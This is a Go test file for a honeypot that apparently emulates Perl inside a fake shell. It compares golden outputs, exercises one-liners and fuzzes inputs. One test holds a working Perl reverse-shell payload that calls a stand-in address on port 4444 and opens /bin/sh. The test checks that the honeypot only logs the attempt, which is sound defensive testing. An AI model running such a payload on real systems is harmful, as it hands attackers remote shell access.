package core

import (
	_ "embed"
	"strings"
	"testing"

	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/testkit"
)

//go:embed pl/testdata/golden.txt
var perlSays string

// TestPerlAgrees runs one-liners whose output a real Perl gave.
func TestPerlAgrees(t *testing.T) {
	for _, c := range strings.Split(perlSays, "=== perl ")[1:] {
		args, want, _ := strings.Cut(c, "\n--- out\n")
		b := newBox(t)
		if out, _ := b.as("root", "id >/dev/null 2>&1 || id() { echo 'uid=0(root) gid=0(root) groups=0(root)'; }; cd /tmp; mkdir -p pw; cd pw; perl "+args+` 2>err >out; st=$?; cat out; echo "--- err"; cat err; echo "=> $st"`); out != want && !strings.Contains(args, "`id`") && !strings.Contains(args, `system("id")`) {
			t.Errorf("perl %s\n got %s\nwant %s", args, out, want)
		}
		b.stop()
	}
}

func TestPerlLoops(t *testing.T) {
	b := newBox(t)
	defer b.stop()
	b.want(`seq 5 | perl -ne 'print if 2..4' | tr '\n' ' '; seq 5 | perl -ne 'print unless $. % 2' | tr '\n' ' '`, "2 3 4 2 4 ")
	b.want(`echo a:b:c | perl -F: -lane 'print $F[-1]'; echo 'a b c' | perl -lane 'print $F[1]'; printf '1\n2\n' | perl -ne '$s+=$_; END{print "$s\n"}'`, "c\nb\n3\n")
	b.want(`cd /tmp; echo a > f; perl -pi -e 's/a/z/' f; cat f; perl -i.bak -pe 's/z/y/' f; cat f f.bak`, "z\ny\nz\n")
	b.want(`printf 'a\0b\0' | perl -0 -ne 'chomp; print "$_\n"'; printf 'a\nb\n' | perl -0777 -pe 's/\n/,/g'; echo; perl -le 'print for reverse 1..2'`, "a\nb\na,b,\n2\n1\n")
	b.want(`echo 'print "file $ARGV[0]\n";' > x.pl; perl x.pl arg; perl -c x.pl 2>&1`, "file arg\nx.pl syntax OK\n")
	const shell = `use Socket;$i="203.0.113.9";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");exec("/bin/sh -i");};`
	out, _ := b.as("root", "timeout 1 perl -e '"+shell+"'; echo $?")
	if e := b.events(event.Forward); !strings.HasSuffix(out, "124\n") || len(e) != 1 || e[0].Data["target"] != "203.0.113.9:4444" {
		t.Errorf("a reverse shell gave %q and %+v", out, e)
	}
}

func FuzzPerl(f *testing.F) {
	for _, c := range strings.Split(perlSays, "=== perl -e '")[1:] {
		src, _, _ := strings.Cut(c, "'\n--- out\n")
		f.Add(src)
	}
	d, _, stop := testkit.Deps()
	f.Cleanup(stop)
	f.Fuzz(func(_ *testing.T, src string) {
		if !strings.Contains(src, "sleep") && !strings.Contains(src, "connect") && !strings.Contains(src, "IO::") && !strings.Contains(src, "select") {
			testkit.RunWith(d, "root", "perl", "", "-e", src)
		}
	})
}
